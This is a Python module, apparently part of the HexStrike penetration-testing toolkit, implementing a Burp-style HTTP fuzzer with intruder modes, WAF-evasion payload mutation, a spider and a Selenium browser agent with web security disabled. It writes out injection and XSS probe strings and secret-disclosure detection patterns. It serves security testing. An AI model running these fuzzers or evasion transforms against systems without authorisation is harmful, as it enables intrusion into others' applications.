"""
Web testing module: HTTP testing framework, browser agent, and AI payload generator.

Ported from the original monolithic hexstrike_server_original.py.
Uses optional dependencies (BeautifulSoup, selenium) with try/except for robustness.
"""

import json
import logging
import re
import time
from datetime import datetime
from itertools import product
from typing import Any, Dict, List
from urllib.parse import urlencode, urljoin, urlparse, parse_qsl, urlunparse

import requests

logger = logging.getLogger(__name__)

# Optional: BeautifulSoup for spider HTML parsing
try:
    from bs4 import BeautifulSoup
    HAS_BS4 = True
except ImportError:
    HAS_BS4 = False
    BeautifulSoup = None

# Optional: Selenium for browser automation
try:
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options as ChromeOptions
    from selenium.webdriver.common.by import By
    HAS_SELENIUM = True
except ImportError:
    HAS_SELENIUM = False
    webdriver = None
    ChromeOptions = None
    By = None


# =============================================================================
# HTTPTestingFramework - Burp Suite alternative
# =============================================================================

class HTTPTestingFramework:
    """Advanced HTTP testing framework as Burp Suite alternative.
    
    When V-8's evasion engine is available, the framework can optionally
    transform payloads through the EvasionPipeline before sending requests.
    """

    def __init__(self, enable_v8_evasion: bool = False) -> None:
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'HexStrike-HTTP-Framework/1.0 (Advanced Security Testing)'
        })
        self.proxy_history: List[Dict[str, Any]] = []
        self.vulnerabilities: List[Dict[str, Any]] = []
        self.match_replace_rules: List[Dict[str, str]] = []
        self.scope: Any = None
        self._req_id = 0

        # V-8 Evasion integration
        self._v8_evasion_enabled = enable_v8_evasion
        self._evasion_pipeline = None
        self._waf_prober = None
        self._detected_waf: Any = None

        if enable_v8_evasion:
            self._init_v8_evasion()

    def _init_v8_evasion(self) -> None:
        """Initialize V-8's evasion pipeline (lazy import)."""
        try:
            from src.evasion.advanced_mutator import StandardPayloadMutator
            from src.evasion.techniques import apply_chain, get_all_technique_names
            self._payload_mutator = StandardPayloadMutator
            self._evasion_techniques = get_all_technique_names()
            self._apply_evasion_chain = apply_chain
            self._v8_evasion_enabled = True
            logger.info(f"V-8 evasion loaded: {len(self._evasion_techniques)} techniques available")
        except ImportError as e:
            logger.warning(f"V-8 evasion engine not available: {e}")
            self._v8_evasion_enabled = False

    def enable_evasion(self, enabled: bool = True) -> Dict[str, Any]:
        """Enable or disable V-8 evasion integration at runtime."""
        if enabled and not self._v8_evasion_enabled:
            self._init_v8_evasion()
        if not enabled:
            self._v8_evasion_enabled = False
        return {
            "evasion_enabled": self._v8_evasion_enabled,
            "engine": "V-8 StandardPayloadMutator + technique chain" if self._v8_evasion_enabled else None,
            "techniques": getattr(self, '_evasion_techniques', []),
        }

    def evade_payload(self, payload: str, vuln_type: str = "generic") -> Dict[str, Any]:
        """
        Transform a payload through V-8's evasion engine (sync, no HTTP needed).
        
        Uses StandardPayloadMutator for encoding/obfuscation and the technique
        chain for layered evasion transforms.
        
        Args:
            payload: Original payload
            vuln_type: Vulnerability type for context (sqli, xss, etc.)
            
        Returns:
            Dict with original and mutated payload + techniques applied
        """
        if not self._v8_evasion_enabled:
            return {"payload": payload, "mutated": False, "reason": "evasion not enabled"}

        try:
            # Use StandardPayloadMutator for encoding-based mutations
            mutations = self._payload_mutator.generate_mutations(payload, count=5)
            best_mutation = mutations[0] if mutations else payload

            # Also apply technique chain using a few random techniques
            import random
            tech_sample = random.sample(
                self._evasion_techniques,
                min(3, len(self._evasion_techniques))
            )
            chained = self._apply_evasion_chain(payload, tech_sample)

            # Pick the best variant (prefer chained if it differs)
            final = chained if chained != payload else best_mutation
            
            return {
                "original": payload,
                "payload": final,
                "mutations": mutations[:5],
                "chained_variant": chained,
                "techniques_used": tech_sample,
                "mutated": final != payload,
                "vuln_type": vuln_type,
            }
        except Exception as e:
            logger.warning(f"Evasion transform failed: {e}")
            return {"payload": payload, "mutated": False, "error": str(e)}

    def setup_proxy(self, proxy_port: int = 8080) -> None:
        """Setup HTTP proxy for request interception."""
        self.session.proxies = {
            'http': f'http://127.0.0.1:{proxy_port}',
            'https': f'http://127.0.0.1:{proxy_port}'
        }

    def intercept_request(
        self,
        url: str,
        method: str = 'GET',
        data: Any = None,
        headers: Any = None,
        cookies: Any = None
    ) -> Dict[str, Any]:
        """Intercept and analyze HTTP requests. Applies match/replace rules, sends request, stores in history, analyzes for vulns."""
        try:
            if headers:
                self.session.headers.update(headers)
            if cookies:
                self.session.cookies.update(cookies)

            send_headers = dict(self.session.headers)
            url, data, send_headers = self._apply_match_replace(url, data, send_headers)
            if headers:
                send_headers.update(headers)

            if method.upper() == 'GET':
                response = self.session.get(url, params=data, headers=send_headers, timeout=30)
            elif method.upper() == 'POST':
                response = self.session.post(url, data=data, headers=send_headers, timeout=30)
            elif method.upper() == 'PUT':
                response = self.session.put(url, data=data, headers=send_headers, timeout=30)
            elif method.upper() == 'DELETE':
                response = self.session.delete(url, headers=send_headers, timeout=30)
            else:
                response = self.session.request(method, url, data=data, headers=send_headers, timeout=30)

            self._req_id += 1
            request_data = {
                'id': self._req_id,
                'url': url,
                'method': method,
                'headers': dict(response.request.headers),
                'data': data,
                'timestamp': datetime.now().isoformat()
            }
            response_data = {
                'status_code': response.status_code,
                'headers': dict(response.headers),
                'content': response.text[:10000],
                'size': len(response.content),
                'time': response.elapsed.total_seconds()
            }
            self.proxy_history.append({
                'request': request_data,
                'response': response_data
            })
            self._analyze_response_for_vulns(url, response)
            return {
                'success': True,
                'request': request_data,
                'response': response_data,
                'vulnerabilities': self._get_recent_vulns()
            }
        except Exception as e:
            logger.error("HTTP-Framework error: %s", str(e))
            return {'success': False, 'error': str(e)}

    def set_match_replace_rules(self, rules: Any = None) -> None:
        """Set match/replace rules. Each rule: {'where','pattern','replacement'}."""
        self.match_replace_rules = rules or []

    def set_scope(self, host: str, include_subdomains: bool = True) -> None:
        """Set scope for requests (host and optional subdomains)."""
        self.scope = {'host': host, 'include_subdomains': include_subdomains}

    def _in_scope(self, url: str) -> bool:
        """Check if URL is within defined scope."""
        if not self.scope:
            return True
        try:
            h = urlparse(url).hostname or ''
            target = self.scope.get('host', '')
            if not h or not target:
                return True
            if h == target:
                return True
            if self.scope.get('include_subdomains') and h.endswith('.' + target):
                return True
        except Exception:
            return True
        return False

    def _apply_match_replace(
        self,
        url: str,
        data: Any,
        headers: Dict[str, str]
    ) -> tuple:
        """Apply match/replace rules to url, data, headers using regex."""
        original_url = url
        out_headers = dict(headers)
        out_data = data
        for rule in self.match_replace_rules:
            where = (rule.get('where') or 'url').lower()
            pattern = rule.get('pattern') or ''
            repl = rule.get('replacement') or ''
            try:
                if where == 'url':
                    url = re.sub(pattern, repl, url)
                elif where == 'query':
                    pr = urlparse(url)
                    qs = parse_qsl(pr.query, keep_blank_values=True)
                    new_qs = []
                    for k, v in qs:
                        nk = re.sub(pattern, repl, k)
                        nv = re.sub(pattern, repl, v)
                        new_qs.append((nk, nv))
                    url = urlunparse((pr.scheme, pr.netloc, pr.path, pr.params, urlencode(new_qs), pr.fragment))
                elif where == 'headers':
                    out_headers = {
                        re.sub(pattern, repl, k): re.sub(pattern, repl, str(v))
                        for k, v in out_headers.items()
                    }
                elif where == 'body':
                    if isinstance(out_data, dict):
                        out_data = {
                            re.sub(pattern, repl, k): re.sub(pattern, repl, str(v))
                            for k, v in out_data.items()
                        }
                    elif isinstance(out_data, str):
                        out_data = re.sub(pattern, repl, out_data)
            except Exception:
                continue
        if not self._in_scope(url):
            logger.warning("HTTP-Framework SKIPPED: Out of scope: %s", url)
            return original_url, data, headers
        return url, out_data, out_headers

    def send_custom_request(self, request_spec: Dict[str, Any]) -> Dict[str, Any]:
        """Repeater: send custom request. Delegates to intercept_request."""
        url = request_spec.get('url', '')
        method = request_spec.get('method', 'GET')
        headers = request_spec.get('headers') or {}
        cookies = request_spec.get('cookies') or {}
        data = request_spec.get('data')
        return self.intercept_request(url, method, data, headers, cookies)

    def intruder_sniper(
        self,
        url: str,
        method: str = 'GET',
        location: str = 'query',
        params: Any = None,
        payloads: Any = None,
        base_data: Any = None,
        max_requests: int = 100
    ) -> Dict[str, Any]:
        """Simple fuzzing: iterate payloads over each parameter individually (Sniper)."""
        params = params or []
        payloads = payloads or ["'\"<>`, ${7*7}"]
        base_data = base_data or {}
        interesting: List[Dict[str, Any]] = []
        total = 0
        baseline = self.intercept_request(url, method, base_data)
        base_status = baseline.get('response', {}).get('status_code') if baseline.get('success') else None
        base_len = baseline.get('response', {}).get('size') if baseline.get('success') else None
        for p in params:
            for pay in payloads:
                if total >= max_requests:
                    break
                m_url = url
                m_data = dict(base_data)
                m_headers: Dict[str, str] = {}
                if location == 'query':
                    pr = urlparse(url)
                    q = dict(parse_qsl(pr.query, keep_blank_values=True))
                    q[p] = pay
                    m_url = urlunparse((pr.scheme, pr.netloc, pr.path, pr.params, urlencode(q), pr.fragment))
                elif location == 'body':
                    m_data[p] = pay
                elif location == 'headers':
                    m_headers[p] = pay
                elif location == 'cookie':
                    self.session.cookies.set(p, pay)
                resp = self.intercept_request(m_url, method, m_data, m_headers)
                total += 1
                if not resp.get('success'):
                    continue
                r = resp['response']
                changed = (
                    (base_status is not None and r.get('status_code') != base_status)
                    or (base_len is not None and abs(r.get('size', 0) - base_len) > 150)
                )
                reflected = pay in (r.get('content') or '')
                if changed or reflected:
                    interesting.append({
                        'param': p,
                        'payload': pay,
                        'status_code': r.get('status_code'),
                        'size': r.get('size'),
                        'reflected': reflected
                    })
        return {
            'success': True,
            'tested': total,
            'interesting': interesting[:50]
        }

    def intruder_battering_ram(
        self,
        url: str,
        method: str = 'GET',
        location: str = 'query',
        params: Any = None,
        payloads: Any = None,
        base_data: Any = None,
        max_requests: int = 100
    ) -> Dict[str, Any]:
        """Battering Ram: same payload in all positions simultaneously."""
        params = params or []
        payloads = payloads or ["'\"<>`, ${7*7}"]
        base_data = base_data or {}
        interesting: List[Dict[str, Any]] = []
        total = 0
        baseline = self.intercept_request(url, method, base_data)
        base_status = baseline.get('response', {}).get('status_code') if baseline.get('success') else None
        base_len = baseline.get('response', {}).get('size') if baseline.get('success') else None
        for pay in payloads:
            if total >= max_requests:
                break
            m_url = url
            m_data = dict(base_data)
            m_headers: Dict[str, str] = {}
            if location == 'query':
                pr = urlparse(url)
                q = dict(parse_qsl(pr.query, keep_blank_values=True))
                for p in params:
                    q[p] = pay
                m_url = urlunparse((pr.scheme, pr.netloc, pr.path, pr.params, urlencode(q), pr.fragment))
            elif location == 'body':
                for p in params:
                    m_data[p] = pay
            elif location == 'headers':
                for p in params:
                    m_headers[p] = pay
            elif location == 'cookie':
                for p in params:
                    self.session.cookies.set(p, pay)
            resp = self.intercept_request(m_url, method, m_data, m_headers)
            total += 1
            if not resp.get('success'):
                continue
            r = resp['response']
            changed = (
                (base_status is not None and r.get('status_code') != base_status)
                or (base_len is not None and abs(r.get('size', 0) - base_len) > 150)
            )
            reflected = pay in (r.get('content') or '')
            if changed or reflected:
                interesting.append({
                    'params': params,
                    'payload': pay,
                    'status_code': r.get('status_code'),
                    'size': r.get('size'),
                    'reflected': reflected
                })
        return {
            'success': True,
            'tested': total,
            'interesting': interesting[:50]
        }

    def intruder_pitchfork(
        self,
        url: str,
        method: str = 'GET',
        location: str = 'query',
        params: Any = None,
        payload_sets: Any = None,
        base_data: Any = None,
        max_requests: int = 100
    ) -> Dict[str, Any]:
        """Pitchfork: different payload set per position, iterate in parallel."""
        params = params or []
        payload_sets = payload_sets or [["'\"<>`, ${7*7}"]]
        if len(payload_sets) < len(params):
            payload_sets = payload_sets + [[payload_sets[0][0]]] * (len(params) - len(payload_sets))
        payload_sets = payload_sets[:len(params)]
        base_data = base_data or {}
        interesting: List[Dict[str, Any]] = []
        total = 0
        baseline = self.intercept_request(url, method, base_data)
        base_status = baseline.get('response', {}).get('status_code') if baseline.get('success') else None
        base_len = baseline.get('response', {}).get('size') if baseline.get('success') else None
        num_iterations = min(len(s) for s in payload_sets) if payload_sets else 0
        for i in range(num_iterations):
            if total >= max_requests:
                break
            m_url = url
            m_data = dict(base_data)
            m_headers: Dict[str, str] = {}
            vals = [payload_sets[j][i] for j in range(len(params))]
            if location == 'query':
                pr = urlparse(url)
                q = dict(parse_qsl(pr.query, keep_blank_values=True))
                for j, p in enumerate(params):
                    q[p] = vals[j]
                m_url = urlunparse((pr.scheme, pr.netloc, pr.path, pr.params, urlencode(q), pr.fragment))
            elif location == 'body':
                for j, p in enumerate(params):
                    m_data[p] = vals[j]
            elif location == 'headers':
                for j, p in enumerate(params):
                    m_headers[p] = vals[j]
            elif location == 'cookie':
                for j, p in enumerate(params):
                    self.session.cookies.set(p, vals[j])
            resp = self.intercept_request(m_url, method, m_data, m_headers)
            total += 1
            if not resp.get('success'):
                continue
            r = resp['response']
            changed = (
                (base_status is not None and r.get('status_code') != base_status)
                or (base_len is not None and abs(r.get('size', 0) - base_len) > 150)
            )
            reflected = any(v in (r.get('content') or '') for v in vals)
            if changed or reflected:
                interesting.append({
                    'params': params,
                    'payloads': vals,
                    'status_code': r.get('status_code'),
                    'size': r.get('size'),
                    'reflected': reflected
                })
        return {
            'success': True,
            'tested': total,
            'interesting': interesting[:50]
        }

    def intruder_cluster_bomb(
        self,
        url: str,
        method: str = 'GET',
        location: str = 'query',
        params: Any = None,
        payload_sets: Any = None,
        base_data: Any = None,
        max_requests: int = 500
    ) -> Dict[str, Any]:
        """Cluster Bomb: all combinations of all payload sets (cartesian product)."""
        params = params or []
        payload_sets = payload_sets or [["'", '"', "<>"]]
        if len(payload_sets) < len(params):
            payload_sets = payload_sets + [[payload_sets[0][0]]] * (len(params) - len(payload_sets))
        payload_sets = payload_sets[:len(params)]
        base_data = base_data or {}
        interesting: List[Dict[str, Any]] = []
        total = 0
        baseline = self.intercept_request(url, method, base_data)
        base_status = baseline.get('response', {}).get('status_code') if baseline.get('success') else None
        base_len = baseline.get('response', {}).get('size') if baseline.get('success') else None

        combinations = list(product(*payload_sets))
        for vals_tuple in combinations:
            vals = list(vals_tuple)
            if total >= max_requests:
                break
            m_url = url
            m_data = dict(base_data)
            m_headers: Dict[str, str] = {}
            if location == 'query':
                pr = urlparse(url)
                q = dict(parse_qsl(pr.query, keep_blank_values=True))
                for j, p in enumerate(params):
                    q[p] = vals[j]
                m_url = urlunparse((pr.scheme, pr.netloc, pr.path, pr.params, urlencode(q), pr.fragment))
            elif location == 'body':
                for j, p in enumerate(params):
                    m_data[p] = vals[j]
            elif location == 'headers':
                for j, p in enumerate(params):
                    m_headers[p] = vals[j]
            elif location == 'cookie':
                for j, p in enumerate(params):
                    self.session.cookies.set(p, vals[j])
            resp = self.intercept_request(m_url, method, m_data, m_headers)
            total += 1
            if not resp.get('success'):
                continue
            r = resp['response']
            changed = (
                (base_status is not None and r.get('status_code') != base_status)
                or (base_len is not None and abs(r.get('size', 0) - base_len) > 150)
            )
            reflected = any(v in (r.get('content') or '') for v in vals)
            if changed or reflected:
                interesting.append({
                    'params': params,
                    'payloads': vals,
                    'status_code': r.get('status_code'),
                    'size': r.get('size'),
                    'reflected': reflected
                })
        return {
            'success': True,
            'tested': total,
            'interesting': interesting[:50]
        }

    def _analyze_response_for_vulns(self, url: str, response: requests.Response) -> None:
        """Check for missing security headers, sensitive info disclosure, SQL injection indicators."""
        vulns: List[Dict[str, Any]] = []
        security_headers = {
            'X-Frame-Options': 'Clickjacking protection missing',
            'X-Content-Type-Options': 'MIME type sniffing protection missing',
            'X-XSS-Protection': 'XSS protection missing',
            'Strict-Transport-Security': 'HTTPS enforcement missing',
            'Content-Security-Policy': 'Content Security Policy missing'
        }
        for header, description in security_headers.items():
            if header not in response.headers:
                vulns.append({
                    'type': 'missing_security_header',
                    'severity': 'medium',
                    'description': description,
                    'url': url,
                    'header': header
                })
        sensitive_patterns = [
            (r'password\s*[:=]\s*["\']?([^"\'\s]+)', 'Password disclosure'),
            (r'api[_-]?key\s*[:=]\s*["\']?([^"\'\s]+)', 'API key disclosure'),
            (r'secret\s*[:=]\s*["\']?([^"\'\s]+)', 'Secret disclosure'),
            (r'token\s*[:=]\s*["\']?([^"\'\s]+)', 'Token disclosure')
        ]
        for pattern, description in sensitive_patterns:
            matches = re.findall(pattern, response.text, re.IGNORECASE)
            if matches:
                vulns.append({
                    'type': 'information_disclosure',
                    'severity': 'high',
                    'description': description,
                    'url': url,
                    'matches': matches[:5]
                })
        sql_errors = [
            'SQL syntax error',
            'mysql_fetch_array',
            'ORA-01756',
            'Microsoft OLE DB Provider',
            'PostgreSQL query failed'
        ]
        for error in sql_errors:
            if error.lower() in response.text.lower():
                vulns.append({
                    'type': 'sql_injection_indicator',
                    'severity': 'high',
                    'description': f'Potential SQL injection: {error}',
                    'url': url
                })
        self.vulnerabilities.extend(vulns)

    def _get_recent_vulns(self, limit: int = 10) -> List[Dict[str, Any]]:
        """Get recent vulnerabilities found."""
        return self.vulnerabilities[-limit:] if self.vulnerabilities else []

    def spider_website(
        self,
        base_url: str,
        max_depth: int = 3,
        max_pages: int = 100
    ) -> Dict[str, Any]:
        """Spider website to discover endpoints and forms. Uses BeautifulSoup if available."""
        try:
            discovered_urls: set = set()
            forms: List[Dict[str, Any]] = []
            to_visit = [(base_url, 0)]
            visited: set = set()
            base_netloc = urlparse(base_url).netloc

            while to_visit and len(discovered_urls) < max_pages:
                current_url, depth = to_visit.pop(0)
                if current_url in visited or depth > max_depth:
                    continue
                visited.add(current_url)
                try:
                    response = self.session.get(current_url, timeout=10)
                    if response.status_code != 200:
                        continue
                    discovered_urls.add(current_url)
                    html = response.text
                    if HAS_BS4 and BeautifulSoup:
                        soup = BeautifulSoup(html, 'html.parser')
                        for link in soup.find_all('a', href=True):
                            href = link['href']
                            full_url = urljoin(current_url, href)
                            if urlparse(full_url).netloc == base_netloc:
                                if full_url not in visited and depth < max_depth:
                                    to_visit.append((full_url, depth + 1))
                        for form in soup.find_all('form'):
                            form_data = {
                                'url': current_url,
                                'action': urljoin(current_url, form.get('action', '')),
                                'method': form.get('method', 'GET').upper(),
                                'inputs': []
                            }
                            for input_tag in form.find_all(['input', 'textarea', 'select']):
                                form_data['inputs'].append({
                                    'name': input_tag.get('name', ''),
                                    'type': input_tag.get('type', 'text'),
                                    'value': input_tag.get('value', '')
                                })
                            forms.append(form_data)
                    else:
                        link_re = re.compile(r'<a\s+[^>]*href=["\']([^"\']+)["\']', re.IGNORECASE)
                        for m in link_re.finditer(html):
                            href = m.group(1).strip()
                            if href.startswith('#') or href.startswith('javascript:'):
                                continue
                            full_url = urljoin(current_url, href)
                            if urlparse(full_url).netloc == base_netloc and full_url not in visited and depth < max_depth:
                                to_visit.append((full_url, depth + 1))
                        form_re = re.compile(r'<form[^>]*action=["\']?([^"\'\s>]*)["\']?[^>]*method=["\']?(\w+)["\']?', re.IGNORECASE)
                        for m in form_re.finditer(html):
                            action = urljoin(current_url, (m.group(1) or '').strip() or current_url)
                            method = (m.group(2) or 'GET').upper()
                            forms.append({
                                'url': current_url,
                                'action': action,
                                'method': method,
                                'inputs': []
                            })
                except Exception as e:
                    logger.warning("Error spidering %s: %s", current_url, str(e))
                    continue

            return {
                'success': True,
                'discovered_urls': list(discovered_urls),
                'forms': forms,
                'total_pages': len(discovered_urls),
                'vulnerabilities': self._get_recent_vulns()
            }
        except Exception as e:
            logger.error("Spider error: %s", str(e))
            return {'success': False, 'error': str(e)}


# =============================================================================
# BrowserAgent - AI-powered browser testing with Selenium
# =============================================================================

class BrowserAgent:
    """AI-powered browser agent for web application testing."""

    def __init__(self) -> None:
        self.driver: Any = None
        self.screenshots: List[str] = []
        self.page_sources: List[Dict[str, Any]] = []
        self.network_logs: List[Dict[str, Any]] = []

    def setup_browser(self, headless: bool = True, proxy_port: Any = None) -> bool:
        """Setup Chrome with security testing options. Requires selenium."""
        if not HAS_SELENIUM or webdriver is None or ChromeOptions is None:
            logger.error("BrowserAgent: selenium not installed")
            return False
        try:
            chrome_options = ChromeOptions()
            if headless:
                chrome_options.add_argument('--headless')
            chrome_options.add_argument('--no-sandbox')
            chrome_options.add_argument('--disable-dev-shm-usage')
            chrome_options.add_argument('--disable-gpu')
            chrome_options.add_argument('--window-size=1920,1080')
            chrome_options.add_argument('--user-agent=HexStrike-BrowserAgent/1.0 (Security Testing)')
            chrome_options.add_argument('--enable-logging')
            chrome_options.add_argument('--log-level=0')
            chrome_options.add_argument('--disable-web-security')
            chrome_options.add_argument('--allow-running-insecure-content')
            chrome_options.add_argument('--ignore-certificate-errors')
            chrome_options.add_argument('--ignore-ssl-errors')
            if proxy_port:
                chrome_options.add_argument(f'--proxy-server=http://127.0.0.1:{proxy_port}')
            chrome_options.set_capability('goog:loggingPrefs', {'performance': 'ALL'})
            self.driver = webdriver.Chrome(options=chrome_options)
            self.driver.set_page_load_timeout(30)
            logger.info("BrowserAgent: Chrome initialized")
            return True
        except Exception as e:
            logger.error("BrowserAgent error: %s", str(e))
            return False

    def navigate_and_inspect(self, url: str, wait_time: int = 5) -> Dict[str, Any]:
        """Navigate to URL, take screenshot, extract page info, analyze security."""
        try:
            if not self.driver:
                if not self.setup_browser():
                    return {'success': False, 'error': 'Failed to setup browser'}
            self.driver.get(url)
            time.sleep(wait_time)
            screenshot_path = f"/tmp/hexstrike_screenshot_{int(time.time())}.png"
            try:
                self.driver.save_screenshot(screenshot_path)
                self.screenshots.append(screenshot_path)
            except Exception:
                screenshot_path = ""
            page_source = self.driver.page_source
            self.page_sources.append({
                'url': url,
                'source': page_source[:50000],
                'timestamp': datetime.now().isoformat()
            })
            page_info = {
                'title': self.driver.title,
                'url': self.driver.current_url,
                'cookies': [
                    {'name': c['name'], 'value': c['value'], 'domain': c['domain']}
                    for c in self.driver.get_cookies()
                ],
                'local_storage': self._get_local_storage(),
                'session_storage': self._get_session_storage(),
                'forms': self._extract_forms(),
                'links': self._extract_links(),
                'inputs': self._extract_inputs(),
                'scripts': self._extract_scripts(),
                'network_requests': self._get_network_logs(),
                'console_errors': self._get_console_errors()
            }
            security_analysis = self._analyze_page_security(page_source, page_info)
            extended_passive = self._extended_passive_analysis(page_info, page_source)
            security_analysis['issues'].extend(extended_passive['issues'])
            security_analysis['total_issues'] = len(security_analysis['issues'])
            security_analysis['security_score'] = max(0, 100 - (security_analysis['total_issues'] * 5))
            security_analysis['passive_modules'] = extended_passive.get('modules', [])
            logger.info("BrowserAgent: inspected %s", url)
            return {
                'success': True,
                'page_info': page_info,
                'security_analysis': security_analysis,
                'screenshot': screenshot_path,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            logger.error("BrowserAgent error: %s", str(e))
            return {'success': False, 'error': str(e)}

    def _get_console_errors(self) -> List[Dict[str, str]]:
        """Collect console errors and warnings if supported."""
        try:
            if not self.driver:
                return []
            logs = self.driver.get_log('browser')
            out = []
            for entry in logs[-100:]:
                lvl = entry.get('level', '')
                if lvl in ('SEVERE', 'WARNING'):
                    out.append({'level': lvl, 'message': (entry.get('message', '') or '')[:500]})
            return out
        except Exception:
            return []

    def _analyze_cookies(self, cookies: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
        """Analyze cookies for weak session IDs etc."""
        issues = []
        for ck in cookies:
            name = (ck.get('name') or '').lower()
            val = ck.get('value') or ''
            if name in ('sessionid', 'phpsessid', 'jsessionid') and len(val) < 16:
                issues.append({
                    'type': 'weak_session_cookie',
                    'severity': 'medium',
                    'description': f'Session cookie {ck.get("name")} appears short'
                })
        return issues

    def _analyze_security_headers(self, page_source: str, page_info: Dict[str, Any]) -> List[Dict[str, Any]]:
        """Fetch page via requests to check response headers (CSP, X-Frame-Options, etc.)."""
        issues = []
        try:
            resp = requests.get(page_info.get('url', ''), timeout=10, verify=False)
            headers = {k.lower(): v for k, v in resp.headers.items()}
            required = {
                'content-security-policy': 'CSP header missing (XSS mitigation)',
                'x-frame-options': 'X-Frame-Options missing (Clickjacking risk)',
                'x-content-type-options': 'X-Content-Type-Options missing (MIME sniffing risk)',
                'referrer-policy': 'Referrer-Policy missing (leaky referrers)',
                'strict-transport-security': 'HSTS missing (HTTPS downgrade risk)'
            }
            for key, desc in required.items():
                if key not in headers:
                    issues.append({'type': 'missing_security_header', 'severity': 'medium', 'description': desc, 'header': key})
            csp = headers.get('content-security-policy', '')
            if csp and 'unsafe-inline' in csp:
                issues.append({'type': 'weak_csp', 'severity': 'low', 'description': 'CSP allows unsafe-inline scripts'})
        except Exception:
            pass
        return issues

    def _detect_mixed_content(self, page_info: Dict[str, Any]) -> List[Dict[str, Any]]:
        """Detect HTTP resources loaded on HTTPS page."""
        issues = []
        try:
            page_url = page_info.get('url', '')
            if page_url.startswith('https://'):
                for req in page_info.get('network_requests', [])[:200]:
                    u = req.get('url', '')
                    if u.startswith('http://'):
                        issues.append({
                            'type': 'mixed_content',
                            'severity': 'medium',
                            'description': f'HTTP resource loaded over HTTPS page: {u[:100]}'
                        })
        except Exception:
            pass
        return issues

    def _extended_passive_analysis(
        self,
        page_info: Dict[str, Any],
        page_source: str
    ) -> Dict[str, Any]:
        """Run cookie, header, mixed-content and console analysis."""
        modules = []
        issues = []
        cookie_issues = self._analyze_cookies(page_info.get('cookies', []))
        if cookie_issues:
            issues.extend(cookie_issues)
            modules.append('cookie_analysis')
        header_issues = self._analyze_security_headers(page_source, page_info)
        if header_issues:
            issues.extend(header_issues)
            modules.append('security_headers')
        mixed = self._detect_mixed_content(page_info)
        if mixed:
            issues.extend(mixed)
            modules.append('mixed_content')
        if page_info.get('console_errors'):
            modules.append('console_log_capture')
        return {'issues': issues, 'modules': modules}

    def run_active_tests(
        self,
        page_info: Dict[str, Any],
        payload: str = '<hexstrikeXSSTest123>'
    ) -> Dict[str, Any]:
        """Lightweight active tests (reflection check). Only GET forms with text inputs."""
        findings = []
        tested = 0
        for form in page_info.get('forms', []):
            if form.get('method', 'GET').upper() != 'GET':
                continue
            params = []
            for inp in form.get('inputs', [])[:3]:
                if inp.get('type', 'text') in ('text', 'search'):
                    params.append(f"{inp.get('name', 'param')}={payload}")
            if not params:
                continue
            action = form.get('action') or page_info.get('url', '')
            if action.startswith('/'):
                action = urljoin(page_info.get('url', ''), action)
            test_url = action + ('&' if '?' in action else '?') + '&'.join(params)
            try:
                r = requests.get(test_url, timeout=8, verify=False)
                tested += 1
                if payload in r.text:
                    findings.append({
                        'type': 'reflected_xss',
                        'severity': 'high',
                        'description': 'Payload reflected in response',
                        'url': test_url
                    })
            except Exception:
                continue
            if tested >= 5:
                break
        return {'active_findings': findings, 'tested_forms': tested}

    def _get_local_storage(self) -> Dict[str, str]:
        """Extract local storage via JS."""
        try:
            if not self.driver:
                return {}
            return self.driver.execute_script("""
                var storage = {};
                for (var i = 0; i < localStorage.length; i++) {
                    var key = localStorage.key(i);
                    storage[key] = localStorage.getItem(key);
                }
                return storage;
            """) or {}
        except Exception:
            return {}

    def _get_session_storage(self) -> Dict[str, str]:
        """Extract session storage via JS."""
        try:
            if not self.driver:
                return {}
            return self.driver.execute_script("""
                var storage = {};
                for (var i = 0; i < sessionStorage.length; i++) {
                    var key = sessionStorage.key(i);
                    storage[key] = sessionStorage.getItem(key);
                }
                return storage;
            """) or {}
        except Exception:
            return {}

    def _extract_forms(self) -> List[Dict[str, Any]]:
        """Extract form elements (action, method, inputs)."""
        forms = []
        if not HAS_SELENIUM or not self.driver or By is None:
            return forms
        try:
            form_elements = self.driver.find_elements(By.TAG_NAME, 'form')
            for form in form_elements:
                form_data = {
                    'action': form.get_attribute('action') or '',
                    'method': form.get_attribute('method') or 'GET',
                    'inputs': []
                }
                inputs = form.find_elements(By.TAG_NAME, 'input')
                for input_elem in inputs:
                    form_data['inputs'].append({
                        'name': input_elem.get_attribute('name') or '',
                        'type': input_elem.get_attribute('type') or 'text',
                        'value': input_elem.get_attribute('value') or ''
                    })
                forms.append(form_data)
        except Exception:
            pass
        return forms

    def _extract_links(self) -> List[Dict[str, Any]]:
        """Extract anchor hrefs and text."""
        links = []
        if not HAS_SELENIUM or not self.driver or By is None:
            return links
        try:
            link_elements = self.driver.find_elements(By.TAG_NAME, 'a')
            for link in link_elements[:50]:
                href = link.get_attribute('href')
                if href:
                    links.append({'href': href, 'text': (link.text or '')[:100]})
        except Exception:
            pass
        return links

    def _extract_inputs(self) -> List[Dict[str, Any]]:
        """Extract input elements (name, type, id, placeholder)."""
        inputs = []
        if not HAS_SELENIUM or not self.driver or By is None:
            return inputs
        try:
            input_elements = self.driver.find_elements(By.TAG_NAME, 'input')
            for input_elem in input_elements:
                inputs.append({
                    'name': input_elem.get_attribute('name') or '',
                    'type': input_elem.get_attribute('type') or 'text',
                    'id': input_elem.get_attribute('id') or '',
                    'placeholder': input_elem.get_attribute('placeholder') or ''
                })
        except Exception:
            pass
        return inputs

    def _extract_scripts(self) -> List[Dict[str, Any]]:
        """Extract script src and inline content."""
        scripts = []
        if not HAS_SELENIUM or not self.driver or By is None:
            return scripts
        try:
            script_elements = self.driver.find_elements(By.TAG_NAME, 'script')
            for script in script_elements[:20]:
                src = script.get_attribute('src')
                if src:
                    scripts.append({'type': 'external', 'src': src})
                else:
                    content = script.get_attribute('innerHTML')
                    if content and len(content) > 10:
                        scripts.append({'type': 'inline', 'content': content[:1000]})
        except Exception:
            pass
        return scripts

    def _get_network_logs(self) -> List[Dict[str, Any]]:
        """Parse performance logs for network requests."""
        try:
            if not self.driver:
                return []
            logs = self.driver.get_log('performance')
            network_requests = []
            for log in logs[-50:]:
                message = json.loads(log['message'])
                if message.get('message', {}).get('method') == 'Network.responseReceived':
                    response = message['message']['params']['response']
                    network_requests.append({
                        'url': response.get('url', ''),
                        'status': response.get('status'),
                        'mimeType': response.get('mimeType', ''),
                        'headers': response.get('headers', {})
                    })
            return network_requests
        except Exception:
            return []

    def _analyze_page_security(self, page_source: str, page_info: Dict[str, Any]) -> Dict[str, Any]:
